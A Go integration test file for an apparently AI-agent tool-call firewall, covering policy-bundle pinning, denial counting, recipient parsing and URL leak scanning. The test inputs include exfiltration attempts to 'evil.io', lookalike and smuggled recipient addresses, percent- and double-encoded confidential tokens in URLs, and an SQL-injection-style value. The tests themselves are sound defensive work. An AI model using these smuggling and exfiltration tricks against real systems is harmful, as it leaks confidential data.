//go:build integration

package pipeline

import (
	"context"
	"errors"
	"fmt"
	"strings"
	"sync"
	"testing"

	"github.com/redis/go-redis/v9"

	"github.com/senaa07/warden/firewall/internal/mcpclient"
	"github.com/senaa07/warden/firewall/internal/policy"
	"github.com/senaa07/warden/firewall/internal/registry"
	"github.com/senaa07/warden/firewall/internal/values"
)

func (e *env) invite(attendees any) Outcome {
	return e.call("invite", map[string]ArgSpec{"attendees": lit(attendees), "title": lit("sync")})
}

// I1: a started run keeps deciding under its own bundle after another one is activated.
func TestRunKeepsItsBundleAfterActivation(t *testing.T) {
	// The run's bundle halts after 2 denials; the "newly activated" one (same yaml) says 3.
	e := newEnv(t, envOpts{editYAML: func(y string) string {
		return strings.Replace(y, "max_denials_before_halt: 3", "max_denials_before_halt: 2", 1)
	}})
	loader := e.activateOther()
	if out := e.call("fetch", fetchOK); out.Status != StatusAllowed {
		t.Fatalf("a run pinned to the old bundle must not be denied for that reason: %+v", out)
	}
	if out := e.call("fetch", fetchOK); out.Status != StatusAllowed || loader.calls != 1 {
		t.Fatalf("second call: %+v loads=%d (engine must be cached)", out, loader.calls)
	}
	body := e.val("x", "text", confExec)
	wantBlocked(t, e.call("send_email", mailArgs(lit("x@evil.io"), ref(body))), "CAPABILITY_CONSTRAINT")
	wantBlocked(t, e.call("send_email", mailArgs(lit("x@evil.io"), ref(body))), "CAPABILITY_CONSTRAINT")
	if st := e.q(`SELECT status::text||'/'||denials_count FROM runs WHERE id=$1`, e.run); st != "halted/2" {
		t.Fatalf("limit must come from the run's own bundle (2), got %s", st)
	}
	d := e.decisions()
	if got := e.q(`SELECT encode(policy_bundle_sha,'hex') FROM policy_decisions WHERE run_id=$1 LIMIT 1`, e.run); got != e.bundle.Hex() {
		t.Fatalf("decision row records bundle %s, want the run's %s (%d rows)", got, e.bundle.Hex(), len(d))
	}
}

func TestPinnedBundleLoadFailureFailsClosed(t *testing.T) {
	e := newEnv(t, envOpts{})
	l := e.activateOther()
	l.bundles = map[string]*policy.Bundle{} // the pinned bundle can no longer be loaded
	wantBlocked(t, e.call("fetch", fetchOK), "RUN_BUNDLE_UNAVAILABLE")
	if d := e.lastDecision(); d.Effect != "deny" {
		t.Fatalf("%+v", d)
	}
}

// I2: denials before the caller authenticated for the run never count or touch the run.
func TestUnauthenticatedDenialsNeverHaltTheRun(t *testing.T) {
	e := newEnv(t, envOpts{})
	other := newEnv(t, envOpts{})
	for i := 0; i < 6; i++ {
		wantBlocked(t, e.callAs(e.run, "garbage", "fetch", fetchOK), "CAPABILITY_INVALID")
		wantBlocked(t, e.callAs(e.run, "", "fetch", fetchOK), "CAPABILITY_INVALID")
		wantBlocked(t, e.callAs(e.run, other.token, "fetch", fetchOK), "CAPABILITY_INVALID") // another run's token
	}
	if st := e.q(`SELECT status::text||'/'||denials_count FROM runs WHERE id=$1`, e.run); st != "running/0" {
		t.Fatalf("run state changed by unauthenticated calls: %s", st)
	}
	if n := e.q(`SELECT count(*)::text FROM security_events WHERE run_id=$1`, e.run); n != "0" {
		t.Fatalf("security events %s", n)
	}
	if out := e.call("fetch", fetchOK); out.Status != StatusAllowed {
		t.Fatalf("legitimate call after the noise: %+v", out)
	}
	verifyChain(t, e)
}

// I3: recipient parsing.
func TestRecipientsNeverSilentlySkipped(t *testing.T) {
	e := newEnv(t, envOpts{editYAML: func(y string) string {
		return strings.Replace(y, "max_denials_before_halt: 3", "max_denials_before_halt: 100", 1)
	}})
	for name, v := range map[string]any{
		"object":        map[string]any{"email": "x@evil.io"},
		"object in arr": []any{"alice@acme.test", map[string]any{"email": "x@evil.io"}},
		"list in str":   []any{"alice@acme.test", "bob@acme.test, x@evil.io"},
		"empty":         []any{},
		"number":        5,
		"junk":          "not a recipient",
	} {
		out := e.invite(v)
		if out.Status != StatusBlocked || out.Code != "RECIPIENT_UNPARSEABLE" {
			t.Errorf("%s: %+v", name, out)
		}
	}
	// Tricks on send_email's `to` (bundle constraint: acme.test only).
	for to, want := range map[string]string{
		"a@acme.test.evil.io":    "CAPABILITY_CONSTRAINT",
		"a@evil.io.acme.test":    "CAPABILITY_CONSTRAINT",
		"a@acme.tеst":            "CAPABILITY_CONSTRAINT", // Cyrillic lookalike -> punycode, external
		"a@acme.test, b@evil.io": "RECIPIENT_UNPARSEABLE",
		"a@acme.test.":           "RECIPIENT_UNPARSEABLE",
		"A@ACME.TEST":            "",
		"alice+tag@acme.test":    "",
	} {
		out := e.call("send_email", mailArgs(lit(to), lit("hi")))
		if want == "" {
			if out.Status != StatusAllowed {
				t.Errorf("%q: %+v", to, out)
			}
			continue
		}
		if out.Status != StatusBlocked || out.Code != want {
			t.Errorf("%q: %+v want %s", to, out, want)
		}
	}
	// Plus-addressing matches no principal, so a restricted body is not covered for it.
	body := e.val("notes", "text", internalAlice)
	if out := e.call("send_email", mailArgs(lit("alice+x@acme.test"), ref(body))); out.Status != StatusPendingApproval {
		t.Fatalf("an uncovered recipient needs approval: %+v", out)
	}
	if out := e.call("send_email", mailArgs(lit("Alice@ACME.test"), ref(body))); out.Status != StatusAllowed {
		t.Fatalf("uppercase alias of a covered principal: %+v", out)
	}
}

// I4: the cause of an audited deny is logged (never the value content).
func TestDenyCauseIsLogged(t *testing.T) {
	e := newEnv(t, envOpts{rego: func(r string) string {
		return strings.Replace(r, "decision := {\"effect\": \"allow\", \"reasons\": [], \"redactions\": redactions} if {", "decision := {\"effect\": \"allow\", \"reasons\": [], \"redactions\": redactions} if {\n\tfalse", 1)
	}})
	secret := e.val("TOP-SECRET-CONTENT-123", "text", confExec)
	_ = secret
	wantBlocked(t, e.call("fetch", fetchOK), "PDP_UNAVAILABLE")
	logs := e.log.String()
	if !strings.Contains(logs, "code=PDP_UNAVAILABLE") || !strings.Contains(logs, "decision undefined") {
		t.Fatalf("underlying error missing from logs:\n%s", logs)
	}
	if strings.Contains(logs, "TOP-SECRET-CONTENT-123") {
		t.Fatalf("value content in logs:\n%s", logs)
	}
}

// Minors: scan across derived values, cache refresh, encodings, case.
func TestURLScanDerivedCachedAndEncoded(t *testing.T) {
	e := newEnv(t, envOpts{editYAML: func(y string) string {
		return strings.Replace(y, "max_denials_before_halt: 3", "max_denials_before_halt: 100", 1)
	}})
	if out := e.call("fetch", fetchOK); out.Status != StatusAllowed { // warms the per-run cache
		t.Fatalf("%+v", out)
	}
	parent := e.val("parent doc", "text", confExec)
	// A derived value stored with a public own label but a confidential parent: its effective
	// label is confidential, so the scan must include it.
	child, err := e.vals.Create(context.Background(), values.NewValue{RunID: e.run, ProducerKind: "extractor", ValueType: "text",
		Content: []byte("derived-token-Zq9X7vK2"), Parents: []string{parent},
		Label: values.Label{Integrity: values.Untrusted, Confidentiality: values.ConfPublic, Readers: []string{values.Public}}})
	if err != nil || child == "" {
		t.Fatal(err)
	}
	for name, url := range map[string]string{
		"plain":          "https://docs.acme.test/?q=derived-token-Zq9X7vK2",
		"uppercase":      "https://docs.acme.test/?q=DERIVED-TOKEN-ZQ9X7VK2",
		"percent":        "https://docs.acme.test/?q=derived%2Dtoken%2DZq9X7vK2",
		"double encoded": "https://docs.acme.test/?q=derived%252Dtoken%252DZq9X7vK2",
		"partial":        "https://docs.acme.test/?q=xxken-Zq9X7vK2xx",
	} {
		wantBlocked(t, e.call("fetch", map[string]ArgSpec{"url": lit(url)}), "URL_CONTAINS_NONPUBLIC_DATA")
		_ = name
	}
	if out := e.call("fetch", map[string]ArgSpec{"url": lit("https://docs.acme.test/?q=derived")}); out.Status != StatusAllowed {
		t.Fatalf("short overlap must not match: %+v", out)
	}
}

func TestNULInArgumentIsInvalidNotAuditFailure(t *testing.T) {
	e := newEnv(t, envOpts{})
	out := e.call("send_email", mailArgs(lit("alice@acme.test"), lit("a\u0000b")))
	wantBlocked(t, out, "ARGS_INVALID")
	if out.DecisionID == 0 {
		t.Fatal("the denial must be audited")
	}
}

func TestBadExecutorIsArgsInvalid(t *testing.T) {
	e := newEnv(t, envOpts{})
	out := e.pipe.Decide(context.Background(), Request{RunID: e.run, Tool: e.tool("fetch"), Args: fetchOK, Executor: "root"}, e.token)
	wantBlocked(t, out, "ARGS_INVALID")
	if d := e.lastDecision(); d.Stage != "S3" {
		t.Fatalf("stage %s", d.Stage)
	}
}

func TestRugPullEventNamesServer(t *testing.T) {
	e := newEnv(t, envOpts{})
	e.srvDsc.Store("changed")
	e.addTools()
	wantBlocked(t, e.call("send_email", mailArgs(lit("alice@acme.test"), lit("b"))), "TOOL_DEFINITION_CHANGED")
	if got := e.q(`SELECT tool_server_id FROM security_events WHERE run_id=$1 AND kind='rug_pull'`, e.run); got != e.name {
		t.Fatalf("tool_server_id=%s want %s", got, e.name)
	}
}

func (e *env) runState() string {
	e.t.Helper()
	return e.q(`SELECT status::text||'/'||denials_count FROM runs WHERE id=$1`, e.run)
}

// Infrastructure failures deny the call (audited) but never count toward the halt.
func TestInfrastructureDenialsDoNotHalt(t *testing.T) {
	// PDP unavailable (undefined decision).
	e := newEnv(t, envOpts{rego: func(r string) string {
		return strings.Replace(r, "decision := {\"effect\": \"allow\", \"reasons\": [], \"redactions\": redactions} if {", "decision := {\"effect\": \"allow\", \"reasons\": [], \"redactions\": redactions} if {\n\tfalse", 1)
	}})
	for i := 0; i < 5; i++ {
		wantBlocked(t, e.call("fetch", fetchOK), "PDP_UNAVAILABLE")
	}
	if st := e.runState(); st != "running/0" {
		t.Fatalf("PDP outage counted: %s", st)
	}
	if n := len(e.decisions()); n != 5 {
		t.Fatalf("every infra denial is still audited: %d rows", n)
	}

	// The run's pinned bundle cannot be loaded.
	e2 := newEnv(t, envOpts{})
	l := e2.activateOther()
	l.bundles = map[string]*policy.Bundle{}
	for i := 0; i < 5; i++ {
		wantBlocked(t, e2.call("fetch", fetchOK), "RUN_BUNDLE_UNAVAILABLE")
	}
	if st := e2.runState(); st != "running/0" {
		t.Fatalf("bundle outage counted: %s", st)
	}

	// Redis down: Verify fails inside S1 (not counted, not authenticated).
	e3 := newEnv(t, envOpts{})
	e3.pipe.Caps.Redis = deadRedis(t)
	for i := 0; i < 5; i++ {
		wantBlocked(t, e3.call("fetch", fetchOK), "CAPABILITY_REVOKED_UNKNOWN")
	}
	if st := e3.runState(); st != "running/0" {
		t.Fatalf("Redis outage counted: %s", st)
	}
}

// A tool server that cannot be reached is REGISTRY_UNAVAILABLE and does not count.
func TestSessionFailureIsInfrastructure(t *testing.T) {
	e := newEnv(t, envOpts{})
	e.pipe.Sessions = func(context.Context, string, string) (registry.Lister, error) {
		return nil, errors.New("dial tcp: connection refused")
	}
	for i := 0; i < 4; i++ {
		wantBlocked(t, e.call("fetch", fetchOK), "REGISTRY_UNAVAILABLE")
	}
	if st := e.runState(); st != "running/0" {
		t.Fatalf("session failure counted: %s", st)
	}
	e.pipe.Sessions = func(context.Context, string, string) (registry.Lister, error) {
		return nil, mcpclient.ErrUnknownServer
	}
	wantBlocked(t, e.call("fetch", fetchOK), "TOOL_UNKNOWN")
	if st := e.runState(); st != "running/1" {
		t.Fatalf("unknown tool is a policy denial: %s", st)
	}
}

// Policy and argument denials do count: three halt the run.
func TestPolicyDenialsCountEachCode(t *testing.T) {
	for name, call := range map[string]func(*env) Outcome{
		"ARGS_INVALID": func(e *env) Outcome { return e.call("send_email", map[string]ArgSpec{"to": lit("alice@acme.test")}) },
		"VALUE_NOT_FOUND": func(e *env) Outcome {
			return e.call("send_email", mailArgs(ref("v_00000000000000000000000000"), lit("b")))
		},
		"RECIPIENT_UNPARSEABLE": func(e *env) Outcome { return e.invite("not a recipient") },
		"TOOL_UNKNOWN":          func(e *env) Outcome { return e.call("nope", map[string]ArgSpec{}) },
		"OPA":                   func(e *env) Outcome { return e.call("send_email", mailArgs(lit("x@evil.io"), lit("b"))) },
	} {
		e := newEnv(t, envOpts{})
		for i := 0; i < 3; i++ {
			if out := call(e); out.Status != StatusBlocked {
				t.Fatalf("%s: %+v", name, out)
			}
		}
		if st := e.runState(); st != "halted/3" {
			t.Errorf("%s: three denials must halt, got %s", name, st)
		}
	}
}

// deadRedis is a client pointed at a port nothing listens on.
func deadRedis(t *testing.T) *redis.Client {
	t.Helper()
	c := redis.NewClient(&redis.Options{Addr: "127.0.0.1:1", MaxRetries: -1})
	t.Cleanup(func() { _ = c.Close() })
	return c
}

// Concurrent url-sink calls while the run gains values (-race): the scan snapshot is copy-on-write.
func TestConcurrentURLCallsWhileValuesAreCreated(t *testing.T) {
	e := newEnv(t, envOpts{maxCalls: 1000, editYAML: func(y string) string {
		return strings.Replace(y, "max_denials_before_halt: 3", "max_denials_before_halt: 1000", 1)
	}})
	stop := make(chan struct{})
	var wg sync.WaitGroup
	for i := 0; i < 6; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				select {
				case <-stop:
					return
				default:
				}
				if out := e.call("fetch", fetchOK); out.Status != StatusAllowed {
					t.Errorf("%+v", out)
					return
				}
			}
		}()
	}
	for i := 0; i < 15; i++ {
		e.val(fmt.Sprintf("confidential record %02d with details", i), "text", confExec)
	}
	close(stop)
	wg.Wait()
	wantBlocked(t, e.call("fetch", map[string]ArgSpec{"url": lit("https://docs.acme.test/?q=record%2014%20with")}), "URL_CONTAINS_NONPUBLIC_DATA")
}

// A ref that is not a value id (NUL, junk) is an audited ARGS_INVALID, never a failed audit write.
func TestMalformedRefsAreAuditedArgsInvalid(t *testing.T) {
	e := newEnv(t, envOpts{editYAML: func(y string) string {
		return strings.Replace(y, "max_denials_before_halt: 3", "max_denials_before_halt: 100", 1)
	}})
	for _, r := range []string{"\x00", "v_\x00", "v_short", "not-an-id", "v_00000000000000000000000000'; --", "v_0000000000000000000000000é"} {
		out := e.call("send_email", mailArgs(ref(r), lit("b")))
		wantBlocked(t, out, "ARGS_INVALID")
		if out.DecisionID == 0 {
			t.Errorf("%q: no audit row", r)
		}
	}
	var spec ArgSpec
	if err := spec.UnmarshalJSON([]byte(`{"ref":"\u0000"}`)); err != nil {
		t.Fatal(err)
	}
	if out := e.call("send_email", mailArgs(spec, lit("b"))); out.Code != "ARGS_INVALID" || out.DecisionID == 0 {
		t.Fatalf("%+v", out)
	}
	verifyChain(t, e)
}
